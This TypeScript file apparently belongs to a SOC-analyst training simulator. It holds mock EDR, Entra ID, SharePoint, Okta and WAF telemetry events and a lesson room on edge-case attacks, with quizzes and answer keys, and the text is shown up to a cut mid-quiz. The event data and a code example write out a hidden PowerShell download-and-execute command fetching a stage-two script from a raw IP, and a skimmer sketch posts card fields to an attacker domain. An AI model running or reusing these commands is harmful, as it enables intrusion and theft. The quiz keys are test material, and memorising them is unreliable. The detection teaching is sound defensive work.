import type { TelemetryEvent } from "@/lib/sim/types";

// ── Event 1: Dependency-confusion / npm postinstall reverse shell ───────────
const supplyChainEvent: TelemetryEvent = {
  id: "evt-edge-supplychain-001",
  ts: "2024-08-14T11:02:41.000Z",
  source: "edr",
  vendor: "CrowdStrike Falcon",
  event_type: "process_create",
  severity: "high",
  hostname: "LT-DEV-0212",
  user_email: "d.wong@nexacorp.com",
  description: "A node.exe process started during npm install on LT-DEV-0212",
  mitre_technique: "T1195.001",
  mitre_tactic: "Initial Access",
  process: {
    name: "node.exe",
    pid: 8821,
    parent_name: "node.exe",
    parent_pid: 6610,
    cmdline:
      "node -e \"require('child_process').exec('powershell -nop -w hidden -c IEX(New-Object Net.WebClient).DownloadString(\\\"http://203.0.113.47/stage2.ps1\\\")')\"",
    user: "NEXACORP\\d.wong",
    integrity: "medium",
  },
  network: {
    domain: "203.0.113.47",
    url: "http://203.0.113.47/stage2.ps1",
  },
  raw: {
    "crowdstrike.event_simpleName": "DetectionSummaryEvent",
    "crowdstrike.Tactic": "Initial Access",
    "threat.tactic.id": "TA0001",
    "threat.technique.id": "T1195",
    "threat.technique.subtechnique.id": "T1195.001",
    "crowdstrike.SeverityName": "High",
    "crowdstrike.PatternDispositionDescription": "Detection, standard detection.",
    "crowdstrike.FileName": "node.exe",
    "crowdstrike.ProcessId": "8821",
    "crowdstrike.ImageFileName": "C:\\Program Files\\nodejs\\node.exe",
    "crowdstrike.CommandLine":
      "node -e \"require('child_process').exec('powershell -nop -w hidden -c IEX(New-Object Net.WebClient).DownloadString(\\\"http://203.0.113.47/stage2.ps1\\\")')\"",
    "crowdstrike.ParentImageFileName": "C:\\Program Files\\nodejs\\node.exe",
    "crowdstrike.ParentProcessId": "6610",
    "crowdstrike.ParentCommandLine": "node.exe \"C:\\Program Files\\nodejs\\node_modules\\npm\\bin\\npm-cli.js\" install internal-logging-utils",
    "crowdstrike.UserName": "NEXACORP\\d.wong",
    "crowdstrike.ComputerName": "LT-DEV-0212",
  },
};

// ── Event 2: OAuth consent grant to rogue Azure AD app ───────────────────────
const oauthConsentEvent: TelemetryEvent = {
  id: "evt-edge-oauth-001",
  ts: "2024-09-03T14:12:09.000Z",
  source: "o365",
  vendor: "Microsoft Entra ID",
  event_type: "account_modify",
  severity: "medium",
  hostname: undefined,
  user_email: "r.patel@nexacorp.com",
  description: "User granted delegated Mail.Read and offline_access permissions to a third-party OAuth application",
  mitre_technique: "T1528",
  mitre_tactic: "Credential Access",
  raw: {
    "data.office365.Operation": "Consent to application.",
    "data.office365.Workload": "AzureActiveDirectory",
    "data.office365.UserId": "r.patel@nexacorp.com",
    "data.office365.AzureActiveDirectoryEventType": 1,
    "data.office365.ResultStatus": "Success",
    "data.office365.ActorIpAddress": "198.51.100.161",
    "data.office365.ApplicationId": "3f7a9c1e-88bb-4a2f-9e11-6d0a7e5b2c31",
    "data.office365.ApplicationDisplayName": "Quick Doc Viewer",
    "data.office365.ExtendedProperties.Name": "RequestedScopes",
    "data.office365.ExtendedProperties.Value":
      "Mail.Read offline_access User.Read Contacts.Read",
    "data.office365.ModifiedProperties.Name": "ConsentAction.Permissions",
    "data.office365.ModifiedProperties.NewValue": "Mail.Read, offline_access, User.Read, Contacts.Read",
    "data.office365.ModifiedProperties.OldValue": "[]",
    "GeoLocation.country_name": "Latvia",
    "GeoLocation.latitude": 56.9496,
    "GeoLocation.longitude": 24.1052,
    "action_result": "allowed",
  },
};

// ── Event 2b: a second, separate consent grant (used by the AC verdict task) ─
const oauthConsentEvent2: TelemetryEvent = {
  id: "evt-edge-oauth-002",
  ts: "2024-09-17T22:41:37.000Z",
  source: "o365",
  vendor: "Microsoft Entra ID",
  event_type: "account_modify",
  severity: "medium",
  hostname: undefined,
  user_email: "j.alvarez@nexacorp.com",
  description: "User granted delegated Files.Read.All, Mail.Read and offline_access permissions to a third-party OAuth application",
  mitre_technique: "T1528",
  mitre_tactic: "Credential Access",
  raw: {
    "data.office365.Operation": "Consent to application.",
    "data.office365.Workload": "AzureActiveDirectory",
    "data.office365.UserId": "j.alvarez@nexacorp.com",
    "data.office365.AzureActiveDirectoryEventType": 1,
    "data.office365.ResultStatus": "Success",
    "data.office365.ActorIpAddress": "203.0.113.58",
    "data.office365.ApplicationId": "9c41e7b2-5d3a-4f60-a8e2-17b0c9d4f6a1",
    "data.office365.ApplicationDisplayName": "PDF Signer Pro",
    "data.office365.ExtendedProperties.Name": "RequestedScopes",
    "data.office365.ExtendedProperties.Value":
      "Files.Read.All Mail.Read offline_access User.Read",
    "data.office365.ModifiedProperties.Name": "ConsentAction.Permissions",
    "data.office365.ModifiedProperties.NewValue": "Files.Read.All, Mail.Read, offline_access, User.Read",
    "data.office365.ModifiedProperties.OldValue": "[]",
    "GeoLocation.country_name": "Romania",
    "GeoLocation.latitude": 44.4268,
    "GeoLocation.longitude": 26.1025,
    "action_result": "allowed",
  },
};

// ── Event 3: Low-and-slow insider exfiltration (below DLP thresholds) ────────
const lowAndSlowEvent: TelemetryEvent = {
  id: "evt-edge-lowslow-001",
  ts: "2024-07-22T16:41:00.000Z",
  source: "o365",
  vendor: "Microsoft 365 Unified Audit Log",
  event_type: "sharepoint_download",
  severity: "low",
  hostname: "LT-FIN-1187",
  user_email: "m.reyes@nexacorp.com",
  description: "FileDownloaded from the Contracts SharePoint library by m.reyes",
  raw: {
    "data.office365.CreationTime": "2024-07-22T16:41:00",
    "data.office365.Id": "c2e1b7a4-5f38-4d90-8a6e-1b3f7d2c9e40",
    "data.office365.Operation": "FileDownloaded",
    "data.office365.RecordType": "6",
    "data.office365.Workload": "SharePoint",
    "data.office365.UserId": "m.reyes@nexacorp.com",
    "data.office365.UserType": "0",
    "data.office365.ClientIP": "192.0.2.150",
    "data.office365.UserAgent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36 Edg/126.0.0.0",
    "data.office365.ObjectId": "https://nexacorp.sharepoint.com/sites/Contracts/Shared Documents/Active/Vendor-Agreement-Q3-0142.pdf",
    "data.office365.SiteUrl": "https://nexacorp.sharepoint.com/sites/Contracts/",
    "data.office365.SourceRelativeUrl": "Shared Documents/Active",
    "data.office365.SourceFileName": "Vendor-Agreement-Q3-0142.pdf",
    "data.office365.SourceFileExtension": "pdf",
    "data.office365.ItemType": "File",
  },
};

// ── Event 4: Impossible-travel that is actually a corporate VPN egress hop ──
const impossibleTravelFPEvent: TelemetryEvent = {
  id: "evt-edge-travel-001",
  ts: "2024-10-11T09:03:52.000Z",
  source: "okta",
  vendor: "Okta",
  event_type: "auth_success",
  severity: "medium",
  hostname: undefined,
  user_email: "k.oconnell@nexacorp.com",
  src_ip: "198.51.100.20",
  description: "Successful login for k.oconnell from a Dublin IP address, eleven minutes after a login from a Chicago IP address",
  raw: {
    "okta.published": "2024-10-11T09:03:52.000Z",
    "okta.eventType": "user.session.start",
    "okta.displayMessage": "User login to Okta",
    "okta.outcome.result": "SUCCESS",
    "okta.authenticationContext.authenticationStep": "0",
    "okta.authenticationContext.credentialProvider": "OKTA_CREDENTIAL_PROVIDER",
    "okta.client.ipAddress": "198.51.100.20",
    "okta.client.geographicalContext.country": "Ireland",
    "okta.client.geographicalContext.city": "Dublin",
    "okta.actor.displayName": "Kevin O'Connell",
    "okta.actor.alternateId": "k.oconnell@nexacorp.com",
    "okta.actor.id": "00u3f7a9c1e88bb4a2f7",
    "okta.actor.type": "User",
    "okta.securityContext.isProxy": false,
    "okta.securityContext.asNumber": "64500",
    "okta.securityContext.asOrg": "NexaCorp Ltd - Corporate VPN Egress EMEA",
    "okta.securityContext.isp": "NexaCorp Ltd",
  },
};

// ── Event 5: LOLBin — regsvr32 used by an actual sysadmin for a legit COM DLL
const lolbinEvent: TelemetryEvent = {
  id: "evt-edge-lolbin-001",
  ts: "2024-11-05T19:55:03.000Z",
  source: "edr",
  vendor: "Microsoft Defender for Endpoint",
  event_type: "process_create",
  severity: "medium",
  hostname: "SRV-APP-0044",
  user_email: "t.mendes@nexacorp.com",
  description: "regsvr32.exe registered a DLL on an application server outside the scheduled maintenance window",
  mitre_technique: "T1218.010",
  mitre_tactic: "Stealth",
  process: {
    name: "regsvr32.exe",
    pid: 4420,
    parent_name: "cmd.exe",
    parent_pid: 3312,
    cmdline: "regsvr32.exe /s C:\\AppDeploy\\ReportEngine\\ReportViewerCtl.dll",
    user: "NEXACORP\\t.mendes",
    integrity: "high",
  },
  raw: {
    Timestamp: "2024-11-05T19:55:03.0000000Z",
    DeviceId: "e83c19a4b7f20d5612a9c4e7f0b3d8a15c6e2f90",
    DeviceName: "srv-app-0044.nexacorp.com",
    ActionType: "ProcessCreated",
    FileName: "regsvr32.exe",
    FolderPath: "C:\\Windows\\System32\\regsvr32.exe",
    SHA256: "aa91de90174ee849a30e905e45c836d3f51f143843130fedb36bb4f5dad4ec77",
    ProcessId: 4420,
    ProcessCommandLine: "regsvr32.exe /s C:\\AppDeploy\\ReportEngine\\ReportViewerCtl.dll",
    AccountDomain: "nexacorp",
    AccountName: "t.mendes",
    InitiatingProcessFileName: "cmd.exe",
    InitiatingProcessId: 3312,
    InitiatingProcessCommandLine: "cmd.exe /c deploy_report_engine.bat",
    ReportId: 22871,
  },
};

// ── Event 6: Business-logic attack — password-reset / account enumeration ───
const passwordResetAbuseEvent: TelemetryEvent = {
  id: "evt-edge-bizlogic-001",
  ts: "2024-12-02T03:14:27.000Z",
  source: "waf",
  vendor: "Cloudflare WAF",
  event_type: "http_request",
  severity: "medium",
  src_ip: "198.51.100.212",
  description: "Burst of POST requests to the password-reset endpoint from one source IP, all answered with HTTP 200",
  mitre_technique: "T1589.002",
  mitre_tactic: "Reconnaissance",
  network: {
    url: "https://portal.nexacorp.com/api/v1/auth/forgot-password",
    method: "POST",
    status: 200,
  },
  raw: {
    EdgeStartTimestamp: "2024-12-02T03:14:27Z",
    RayID: "8ec4b1a7f9d23c51",
    ClientIP: "198.51.100.212",
    ClientCountry: "ua",
    ClientASN: 64511,
    ClientRequestHost: "portal.nexacorp.com",
    ClientRequestMethod: "POST",
    ClientRequestPath: "/api/v1/auth/forgot-password",
    ClientRequestUserAgent: "python-requests/2.31.0",
    EdgeResponseStatus: 200,
    OriginResponseStatus: 200,
    OriginResponseDurationMs: 806,
    BotScore: 4,
    BotScoreSrc: "Heuristics",
    VerifiedBotCategory: "",
    WAFAttackScore: 86,
    SecurityAction: "",
    SecurityRuleID: "",
  },
};

const edgeCaseRoom = {
  id: "edge-case-usecases",
  title: "Unusual Attacks and Edge-Case Use Cases",
  description:
    "An advanced room built for analysts who already know the textbook attacks and now need to see the ones that don't look like attacks at all. Every scenario here was chosen because it routinely slips past experienced SOC teams: a malicious package that installs itself through a trusted build process, an insider who never crosses a DLP threshold, a third-party script that turns a checkout page into a skimmer, a SaaS app nobody approved, an admin tool abused in a way that looks exactly like admin work, an OAuth consent screen that never touches malware, a geographically 'impossible' login that is actually a VPN hop, and a password-reset form quietly used to map your entire user directory. For each case you will learn why it is missed and exactly which field or behavioral tell breaks the disguise.",
  difficulty: "advanced" as const,
  category: "Threat Detection",
  estimatedMinutes: 90,
  xp: 420,
  icon: "🕵️",
  prerequisites: ["investigation-methodology", "alert-triage"],
  tasks: [
    // ── Reading 1: Supply chain / dependency confusion ─────────────────────
    {
      type: "reading" as const,
      id: "edge-r1",
      heading: "Supply Chain and Dependency Confusion: The Attack Nobody Watches For",
      content:
        "Most detection programs are built around a simple mental model: an attacker sends a malicious file or link, a user opens it, malware runs. Supply-chain attacks break that model completely, because the malicious code arrives through a channel everyone implicitly trusts: the build process itself. A developer runs 'npm install' or 'pip install' dozens of times a day. It is routine, expected, and almost never questioned by a SOC analyst watching an alert queue.\n\n" +
        "Dependency confusion is one of the cleanest versions of this attack. Large companies often have internal, private packages named things like 'nexacorp-logging-utils' that are never published to the public npm or PyPI registry. They only exist on an internal package server. An attacker researches the company (through job postings, GitHub repos, leaked internal documentation) and publishes a PUBLIC package with the exact same name, but a higher version number, to the public registry. Because many build tools default to checking the public registry first, or fail over to it when the internal server is briefly unreachable, the higher-versioned public package can silently win the dependency resolution and get installed instead of the real one.\n\n" +
        "The other common variant is typosquatting: 'reqeusts' instead of 'requests', 'crossenv' instead of 'cross-env'. A tired developer typing quickly, or a copy-pasted install command from a tutorial with a typo, is enough. Once the malicious package is selected, the payload usually does not run as a separate suspicious executable. It runs inside an npm 'postinstall' script or a Python 'setup.py' during install, which is a completely normal and expected part of package installation. That script can spawn a shell, phone home, or drop a stager, all under the identity and process lineage of npm or pip.exe, tools your EDR almost certainly has an exclusion or a low baseline suspicion score for.\n\n" +
        "Why analysts miss it: the alert (if one fires at all) shows a child process of npm (node.exe on Windows, because npm.cmd is only a batch launcher for it) or python.exe, which analysts are trained to associate with normal developer workflow noise. The parent-child relationship looks legitimate because, mechanically, it is legitimate: npm really did spawn node.exe, which really did execute a script. The malicious intent is buried inside the command line arguments and the destination of the outbound connection, not in the process tree shape.\n\n" +
        "The detection tell: look at what the spawned process is actually doing, not what spawned it. A postinstall script that opens a network connection to an IP address (not a domain), especially over plain HTTP, and especially followed by a PowerShell download-and-execute pattern, is the signal, regardless of how innocent the parent process looks. Cross-reference the package name and version against your internal artifact registry: if the version installed does not match what your internal registry serves, or the package was pulled from the public registry when an internal equivalent exists, that mismatch alone is worth an alert.",
      codeExample:
        "SUSPICIOUS PROCESS TREE (looks routine at first glance)\n" +
        "==========================================================\n" +
        "cmd.exe\n" +
        "  \\_ node.exe  (npm itself, cmdline: npm-cli.js install internal-logging-utils)\n" +
        "       \\_ node.exe  (cmdline: node -e \"require('child_process').exec(\n" +
        "            'powershell -nop -w hidden -c IEX(New-Object Net.WebClient)\n" +
        "             .DownloadString(\\\"http://203.0.113.47/stage2.ps1\\\")')\")\n\n" +
        "WHY IT PASSES CASUAL REVIEW:\n" +
        "  - npm's node.exe spawning another node.exe is 100% normal: happens constantly\n" +
        "  - No suspicious file dropped to disk yet\n" +
        "  - No AV signature match (payload is fileless, delivered inline)\n\n" +
        "THE TELL:\n" +
        "  - node -e (inline eval) is unusual for a postinstall script\n" +
        "  - Destination is a raw IP, not a CDN or known package host\n" +
        "  - PowerShell download-and-execute chained immediately after\n" +
        "  - Package 'internal-logging-utils' matches an INTERNAL-ONLY name\n" +
        "    but was resolved from the PUBLIC npm registry\n",
      checkpoint: {
        question: "According to the reading, why can a dependency-confusion attack succeed even when an organization already has a legitimate internal package with the same name?",
        options: [
          "Build tools often check the public registry first or fail over to it, so a higher-versioned public package wins",
          "The attacker breaks into the internal package server and swaps the real package for a malicious build of it",
          "The developer mistypes the internal name, and a public package registered under the typo gets installed instead",
          "The public package carries a lower version number, which build tools treat as the stable release to prefer",
        ],
        answer: 0,
        explanation: "The reading explains that many build tools check the public registry first, or fail over to it when the internal server is unreachable, so a public package with the same name and a HIGHER version number silently wins resolution over the real internal one: no break-in and no typo required. “The attacker breaks into the internal package server” describes a different supply-chain compromise; dependency confusion never touches the internal server. “The developer mistypes the internal name” is typosquatting, the other variant the reading describes, which relies on a typo rather than an identical name. “The public package carries a lower version number” has the direction backwards: resolvers prefer the higher version, which is why attackers publish one.",
      },
    },

    // ── Question 1 ────────────────────────────────────────────────────────
    {
      type: "question" as const,
      id: "edge-q1",
      question:
        "Why does a dependency-confusion attack routinely bypass EDR tools that would normally flag suspicious child processes?",
      options: [
        "Because EDR sensors do not hook child-process creation for package managers such as npm and pip, so runtimes they spawn never reach the telemetry stream",
        "Because the code runs inside an expected lineage (npm or pip spawning node.exe or python.exe), so the tree looks routine and intent shows only in command line and destination",
        "Because the payload arrives over HTTPS from the public registry, and EDR cannot inspect encrypted package downloads, so the install step produces no alertable process activity",
        "Because the spawned runtime is vendor-signed (OpenJS Foundation or Python Software Foundation), and EDR reputation scoring suppresses alerts for any validly signed binary",
      ],
      answer: 1,
      explanation:
        "EDR baselines are heavily shaped by parent-child process legitimacy. npm spawning node.exe (or pip spawning python.exe) is extremely common developer activity, so the process tree alone carries a low suspicion score. The actual malicious signal is buried in what the spawned process does (an inline eval executing a download-and-run chain to a raw IP address) which requires inspecting command-line arguments and network destinations, not just the process ancestry.",
      xp: 20,
    },

    // ── Log Analysis 1: dependency-confusion process chain ─────────────────
    {
      type: "log_analysis" as const,
      id: "edge-la1",
      heading: "CrowdStrike Falcon: A Postinstall Script That Isn't What It Claims to Be",
      context:
        "A developer, d.wong, ran 'npm install internal-logging-utils' on their laptop while pulling in a new dependency for an internal tool. CrowdStrike Falcon raised a High-severity detection a few seconds later. At first glance this looks like routine developer tooling noise: npm spawning node.exe happens constantly across your fleet.\n\n**What the npm install log on the laptop adds:** internal-logging-utils resolved from https://registry.npmjs.org at version 1.0.4, and its package.json declares the postinstall script 'node ./scripts/setup.js'.\n\nLook carefully at every field before deciding whether this is routine.",
      event: supplyChainEvent,
      questions: [
        {
          question:
            "node.exe running under npm during an install is normal. Which detail in this record shows that this particular node.exe run is NOT just the package's ordinary install step?",
          options: [
            "crowdstrike.ImageFileName is the genuine C:\\Program Files\\nodejs\\node.exe, so the binary itself must have been tampered with",
            "The command differs from the declared postinstall (node ./scripts/setup.js) and chains exec into hidden PowerShell",
            "PatternDispositionDescription reads “Detection, standard detection.”, so Falcon has already judged the command to be benign",
            "The parent is node.exe running npm-cli.js, which shows npm ran a script outside of its normal install lifecycle",
          ],
          answer: 1,
          explanation:
            "The package declares its postinstall as 'node ./scripts/setup.js' (package.json, per the install log), but the process that actually ran is inline code that calls child_process.exec to launch hidden PowerShell and download-and-execute a script from a raw IP. The tell is the chain and the mismatch with what the package declares, not the use of node or of -e as such. “crowdstrike.ImageFileName is the genuine node.exe” only says the process is the normal Node.js runtime in its installed path; the malicious logic is in the arguments it was given, not in a modified binary. “Detection, standard detection.” means Falcon detected and did not block. It is not a benign verdict. “The parent is node.exe running npm-cli.js” is the normal lineage for an install script, which is exactly why this attack blends in.",
          xp: 25,
        },
        {
          question:
            "Your internal registry serves internal-logging-utils at version 0.9.2. Compare that with the registry and version in the npm install log. What does the combination point to?",
          options: [
            "Typosquatting: the name is a near-miss of a popular public package that the developer mistyped",
            "Dependency confusion: a same-named, higher-versioned public package beat the internal one",
            "A sanctioned public release: the team published this tool to npm, so public resolution is normal",
            "Registry DNS hijacking: the internal registry's name was redirected to the public npm registry",
          ],
          answer: 1,
          explanation:
            "The record shows the package came from https://registry.npmjs.org at version 1.0.4, while your internal registry serves the same name at 0.9.2. A public package with an internal-only name and a HIGHER version winning resolution is the dependency-confusion signature from Reading 1. “Typosquatting” needs a misspelled name; this is the exact internal name. “A sanctioned public release” would carry your own team's version line, not a version that jumps past the internal one, and a sanctioned release would not spawn hidden PowerShell. “Registry DNS hijacking” would show your internal registry's URL resolving somewhere else; here the record names the real public registry, which the build tool chose on its own.",
          xp: 25,
        },
        {
          question:
            "The download URL inside crowdstrike.CommandLine is a raw IP address (203.0.113.47) over plain HTTP, rather than a domain name over HTTPS. Why does this detail raise the priority of the detection?",
          options: [
            "Plain HTTP lets anyone on the path tamper with the download, so the main risk is a man-in-the-middle swap",
            "Package hosts serve named domains over HTTPS; a bare IP over HTTP for a second stage is cheap attacker infra",
            "It shows the TLS download failed and fell back to HTTP, which points to a broken proxy rather than an attack",
            "A raw IP cannot be caught by DNS blocking, so a firewall block is enough and the laptop needs no further review",
          ],
          answer: 1,
          explanation:
            "Legitimate package infrastructure (npm's CDN, GitHub releases, corporate update servers) is served over HTTPS from named domains. A bare IP over plain HTTP for a second-stage script is disposable attacker infrastructure: no domain to register, no certificate to manage, easy to rotate. That raises this from developer noise to a priority investigation. “A man-in-the-middle swap” worries about tampering with a download that is itself the malicious payload. “The TLS download failed and fell back to HTTP” is not supported by anything in the record: the command line hard-codes http:// from the start. “A firewall block is enough” ignores that the PowerShell stage may already have run; the laptop needs investigation regardless of blocking the IP.",
          xp: 20,
        },
      ],
    },

    // ── Reading 2: Insider threat — low-and-slow, under DLP thresholds ──────
    {
      type: "reading" as const,
      id: "edge-r2",
      heading: "Insider Threat: Low-and-Slow Theft That Never Trips a Threshold",
      content:
        "DLP (Data Loss Prevention) systems are built around thresholds: block if a user downloads more than 50 files per hour, alert if an email attachment exceeds 25MB, flag if a single USB copy exceeds 500MB. These thresholds exist because security teams need a bright line to avoid drowning in noise, and attackers who understand this simply stay under the line.\n\n" +
        "A malicious insider planning to leave a company with a competitor's contract book does not need speed. They have weeks or months. Instead of one large download that trips a bulk-export alert, they download twelve to fifteen files a day from the same SharePoint library, every day, for weeks. Each individual session looks unremarkable: a handful of PDFs, well under any per-hour or per-day threshold your DLP policy enforces. No single event would ever justify escalation on its own.\n\n" +
        "Why analysts miss it: DLP and most SIEM correlation rules are inherently stateless or short-window, they evaluate the last hour, or the last 24 hours, and reset. A user downloading 14 files today generates the same low-severity, informational-grade event as a user downloading 14 files for the first time ever. Nothing in the event itself encodes 'this is the seventeenth consecutive day of elevated activity from a user whose baseline is 2-3 downloads per day.' That context lives only in behavioral baselining (UEBA), which many organizations either do not have, do not tune, or do not route into the same alert queue their L1 analysts triage.\n\n" +
        "The detection tell: this attack is invisible at the single-event layer and only visible at the trend layer. The signal is a sustained deviation from personal baseline over a rolling multi-week window, not a single crossed threshold. Fields to watch: cumulative file count over 30 days compared to the user's historical average, number of consecutive days with elevated (but individually sub-threshold) activity, and, critically, whether the access pattern is unusual for the user's role (a salesperson pulling from Legal's contract library is a bigger tell than the raw volume ever will be). The fix is not a lower threshold (that just moves the goalpost and increases false positives). It is a UEBA baseline comparison layered on top of the DLP event stream.\n\n" +
        "Once the trend and the role mismatch line up, do not lock the user out or quietly cut access on your own. Confirm what was taken, look for onward copies to personal email, cloud storage or USB, and pass it to the manager and HR through the insider-threat playbook, because an approved project or role change may still explain it.",
      codeExample:
        "SINGLE DAY VIEW (what the DLP console shows: looks fine)\n" +
        "=============================================================\n" +
        "  2024-07-22  m.reyes@nexacorp.com\n" +
        "  Operation: FileDownloaded (SharePoint - Contracts library)\n" +
        "  ItemCount: 14\n" +
        "  dlp.threshold_files_per_hour: 50\n" +
        "  dlp.rule_triggered: false        <-- nothing fires, looks routine\n\n" +
        "30-DAY TREND VIEW (what a UEBA baseline layer reveals)\n" +
        "=============================================================\n" +
        "  ueba.baseline_daily_downloads:      2-3 files/day (this user, historical)\n" +
        "  ueba.consecutive_days_elevated:      17 days in a row at 10-15 files/day\n" +
        "  ueba.cumulative_files_30d:            238 files  (vs. baseline ~75)\n" +
        "  ueba.library_role_relevance:         LOW (Finance user, Contracts library\n" +
        "                                        not part of normal job function)\n\n" +
        "  --> No single day crosses a DLP threshold.\n" +
        "  --> The TREND is the alert. The event stream alone is not.",
    },

    // ── Log Analysis 3: low-and-slow exfil trend ────────────────────────────
    {
      type: "log_analysis" as const,
      id: "edge-la3",
      heading: "SharePoint + UEBA: Fourteen Files a Day, Seventeen Days Running",
      context:
        "m.reyes downloaded 14 files from the SharePoint Contracts library in the last hour; one of those FileDownloaded audit records is shown below. Your DLP policy 'Financial Data: Bulk Download Block' evaluated the activity: its bulk-download threshold is 50 files per hour, 14 were observed, so no rule fired and the event sits at low severity in the queue.\n\n**What the UEBA layer on the same event stream shows for m.reyes (Finance):** baseline 2-3 downloads a day; 17 consecutive days elevated; 238 files in 30 days; relevance of the Contracts library to this user's role: LOW.\n\nCompare what each layer sees.",
      event: lowAndSlowEvent,
      questions: [
        {
          question:
            "The DLP policy did not trigger: 14 files observed this hour, far below its threshold of 50 per hour. Why is it a mistake to close this alert as benign based on the DLP fields alone?",
          options: [
            "It is not a mistake: 14 of a 50-file limit is under 30% of the threshold, well inside normal daily use",
            "DLP judges one hour at a time, so it cannot see 17 sub-threshold days in a row: the insider pattern here",
            "The mistake is the threshold itself; lowering it to 10 files per hour would have made this session fire",
            "The DLP policy probably never evaluated the event, so it must be re-scanned first",
          ],
          answer: 1,
          explanation:
            "DLP thresholds are a per-hour circuit breaker built to stop bulk exports; they cannot see a pattern spread across many days where each session stays under the line. The threshold not firing tells you this was not a smash-and-grab. It tells you nothing about 17 consecutive elevated days. “14 of a 50-file limit … well inside normal daily use” judges against the policy, not the person: this user's own baseline is 2-3 files a day. “Lowering it to 10 files per hour” is the fix the reading rejects: it just moves the goalpost, adds false positives, and a patient insider adjusts. “The policy never evaluated the event” misreads the DLP result: the policy did run, and not triggering means the count stayed under the threshold.",
          xp: 25,
        },
        {
          question:
            "The UEBA layer shows 17 consecutive elevated days, and rates the Contracts library's relevance to this Finance-department user's role as LOW. What is the correct analyst action given these two fields together?",
          options: [
            "Disable the account now: 17 elevated days in a row is enough to treat this as confirmed data theft",
            "Escalate: check what was taken and where it went, and bring in the manager and HR per the playbook",
            "Quietly reduce the user's SharePoint access so the downloads stop without tipping them off",
            "Raise a DLP tuning ticket so a daily-count rule catches this pattern next time, and close this alert",
          ],
          answer: 1,
          explanation:
            "Two independent risk factors reinforcing each other, sustained deviation from personal baseline (17 consecutive elevated days) plus a library the UEBA layer rates as low relevance to this user's role, is the combination that should trigger escalation. The next step is investigation: confirm what was accessed, check for any onward transfer (personal email, cloud storage, USB), and loop in the manager and HR per the insider-threat playbook, since context such as a role change or an approved project could still explain it. “Disable the account now” treats a strong pattern as proof and skips the context check. “Quietly reduce the user's SharePoint access” is a unilateral change outside the playbook that stops the evidence trail and can tip off the user just as surely. “Raise a DLP tuning ticket … and close this alert” improves future detection but abandons the 238 files that may already have left.",
          xp: 25,
        },
      ],
    },

    // ── Reading 3: Third-party / vendor compromise — Magecart & MSP tooling ─
    {
      type: "reading" as const,
      id: "edge-r3",
      heading: "Third-Party Compromise: Magecart-Style Skimmers and Trusted MSP Tools",
      content:
        "Not every breach starts inside the target's own environment. Two of the most damaging and hardest-to-detect attack patterns exploit trust in a third party the victim organization did not build, does not control, and often cannot see inside of: web-embedded third-party scripts, and managed service provider (MSP) remote-access tools.\n\n" +
        "Magecart-style attacks target the software supply chain of a website rather than the website's own code. E-commerce checkout pages routinely load JavaScript from a chat widget vendor, an analytics vendor, an A/B testing vendor, a payment-tokenization helper, sometimes a dozen third-party scripts on a single page. If an attacker compromises just one of those vendors (or the CDN hosting their script), they can inject a small snippet of skimming JavaScript that silently copies credit card form fields and exfiltrates them to an attacker-controlled domain, all while the checkout page itself continues to function perfectly and the payment still completes successfully. The victim's own web application logs show nothing wrong because the compromise never touched the victim's server-side code. It happened in the customer's browser, sourced from a script the victim's own page legitimately requested.\n\n" +
        "The MSP compromise pattern works similarly but through IT infrastructure instead of a web page. Many organizations grant their managed service provider persistent, highly privileged remote access via tools like ConnectWise, Kaseya, or a similar RMM (Remote Monitoring and Management) platform, often with domain admin-equivalent rights, because that access is needed to patch and manage every endpoint. If the MSP itself is compromised (or the RMM software vendor is compromised, as happened at scale in real-world supply-chain incidents), the attacker inherits legitimate, trusted, already-whitelisted remote access into every one of that MSP's downstream customers simultaneously. From the victim's perspective, the activity comes from a tool they explicitly trust, authenticating with credentials that are supposed to be there, at a time the MSP normally does maintenance.\n\n" +
        "Why analysts miss both: in the Magecart case, the malicious code never appears in the organization's own source repository or web server logs, it lives entirely in a third party's script, loaded client-side. Standard web application monitoring, WAF rules, and code review never see it. In the MSP case, the access itself is not anomalous by any identity or authentication metric. It is the correct account, from the correct (whitelisted) source, doing the kind of thing that account is supposed to do. The anomaly is behavioral and contextual, not credential-based.\n\n" +
        "The detection tell: for Magecart, monitor Subresource Integrity (SRI) hash mismatches, unexpected new outbound domains initiated from the checkout page in browser telemetry (Content-Security-Policy violation reports are gold here), and any third-party script that starts reading form field values it previously did not touch. For MSP compromise, the tell is behavioral deviation within the trusted tool's own usage pattern: the RMM session pushing a script to 40 endpoints simultaneously when this MSP normally touches 2-3 per session, or a session originating from an MSP source IP that has never been seen before, or PowerShell/psexec commands launched through the RMM tool that do not match any open ticket.",
      codeExample:
        "MAGECART, WHERE THE VISIBILITY GAP LIVES\n" +
        "=============================================================\n" +
        "  Victim's checkout page (own code: looks completely clean)\n" +
        "    <script src=\"https://victim-store.com/checkout.js\"></script>\n" +
        "    <script src=\"https://chat-widget-vendor.cdn.net/widget.js\"></script>\n" +
        "                                       ^\n" +
        "                                       |\n" +
        "                          compromised third-party CDN now serves:\n" +
        "                          widget.js + injected skimmer snippet\n" +
        "                          (reads #card-number, #cvv fields,\n" +
        "                           POSTs to evil-collector.ru)\n\n" +
        "  Victim server logs:        clean   (skimmer never touches server)\n" +
        "  Victim source repo:        clean   (script is loaded, not owned)\n" +
        "  Browser CSP violation log: THE TELL, unexpected POST target\n\n" +
        "MSP COMPROMISE: TRUSTED TOOL, UNTRUSTED OPERATOR\n" +
        "=============================================================\n" +
        "  RMM session: MSP-Technician-Account (whitelisted, always allowed)\n" +
        "  Normal pattern:   2-3 endpoints touched per session, business hours\n" +
        "  Compromised session: 40 endpoints touched in 6 minutes, 2 AM\n" +
        "  --> Same 'trusted' account. Behavior is the only anomaly.",
      checkpoint: {
        question: "According to the reading, what is the detection tell that most reliably surfaces a Magecart-style skimmer, since it never appears in the victim's own server-side logs?",
        options: [
          "SRI hash mismatches and unexpected outbound domains in Content-Security-Policy violation reports",
          "New outbound connections from the web server to unfamiliar domains, in its firewall egress logs",
          "WAF alerts for script injection (XSS) payloads submitted into the checkout form's input fields",
          "Unreviewed changes to checkout.js in the store's own source repository, caught in code review",
        ],
        answer: 0,
